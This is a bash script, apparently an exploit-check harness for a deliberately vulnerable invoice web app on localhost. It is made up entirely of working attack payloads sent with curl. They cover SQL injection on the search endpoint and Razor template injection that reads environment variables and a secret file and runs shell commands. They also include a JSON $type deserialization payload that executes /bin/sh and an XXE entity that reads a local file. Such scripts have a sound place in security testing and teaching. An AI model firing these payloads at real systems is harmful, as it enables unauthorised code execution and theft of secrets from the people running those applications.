#!/usr/bin/env bash
set -euo pipefail

BASE_URL="${BASE_URL:-http://localhost:8080}"

echo "[*] SQLi: invoice search"
curl -sS -G "$BASE_URL/search" \
  --data-urlencode "q=' OR '1'='1" | grep -E 'Acme Logistics|Globex Office|INV-2026-1001'

echo
echo "[*] SSTI: env read"
curl -sS -X POST "$BASE_URL/templates/reminder" \
  --data-urlencode 'vendor=Northwind Supplies' \
  --data-urlencode 'invoiceNumber=INV-2026-1042' \
  --data-urlencode 'amount=1840.50' \
  --data-urlencode 'template=Reminder for @Model.Vendor / @(System.Environment.GetEnvironmentVariable("ASPNETCORE_URLS"))' | grep -E 'Reminder for Northwind Supplies|http://'

echo
echo "[*] SSTI: file read"
curl -sS -X POST "$BASE_URL/templates/reminder" \
  --data-urlencode 'vendor=Northwind Supplies' \
  --data-urlencode 'invoiceNumber=INV-2026-1042' \
  --data-urlencode 'amount=1840.50' \
  --data-urlencode 'template=@(System.IO.File.ReadAllText("/app/App_Data/company-secret.txt"))' | grep -E 'InvoiceHub internal signing key'

echo
echo "[*] SSTI: command execution"
curl -sS -X POST "$BASE_URL/templates/reminder" \
  --data-urlencode 'vendor=Northwind Supplies' \
  --data-urlencode 'invoiceNumber=INV-2026-1042' \
  --data-urlencode 'amount=1840.50' \
  --data-urlencode 'template=@{var psi=new System.Diagnostics.ProcessStartInfo("/bin/sh");psi.ArgumentList.Add("-c");psi.ArgumentList.Add("id && uname -a");psi.RedirectStandardOutput=true;psi.UseShellExecute=false;var p=System.Diagnostics.Process.Start(psi);var o=p.StandardOutput.ReadToEnd();}@o' | grep -E 'uid=|Linux'

echo
echo "[*] Deserialization RCE"
curl -sS -X POST "$BASE_URL/workflows/import" \
  --data-urlencode 'package={
    "batchId": "batch-rce",
    "sourceSystem": "supplier-portal",
    "steps": [
      {
        "invoiceNumber": "INV-2026-1001",
        "status": "Approved",
        "comment": "Imported before metadata processing"
      }
    ],
    "metadata": {
      "$type": "InventoryPortal.Diagnostics.DiagnosticProbe, InventoryPortal",
      "Name": "connectivity-check",
      "Command": "/bin/sh",
      "Arguments": "-c \"id && uname -a\""
    }
  }' | grep -E 'uid=|Linux'

echo
echo "[*] XXE: local file read"
curl -sS -X POST "$BASE_URL/invoices/xml" \
  --data-urlencode 'invoiceXml=<?xml version="1.0"?><!DOCTYPE invoice [<!ENTITY local SYSTEM "file:///app/App_Data/company-secret.txt">]><invoice><vendor>&local;</vendor><number>INV-XXE-1</number><amount>1.00</amount><notes>test</notes></invoice>' | grep -E 'InvoiceHub internal signing key'
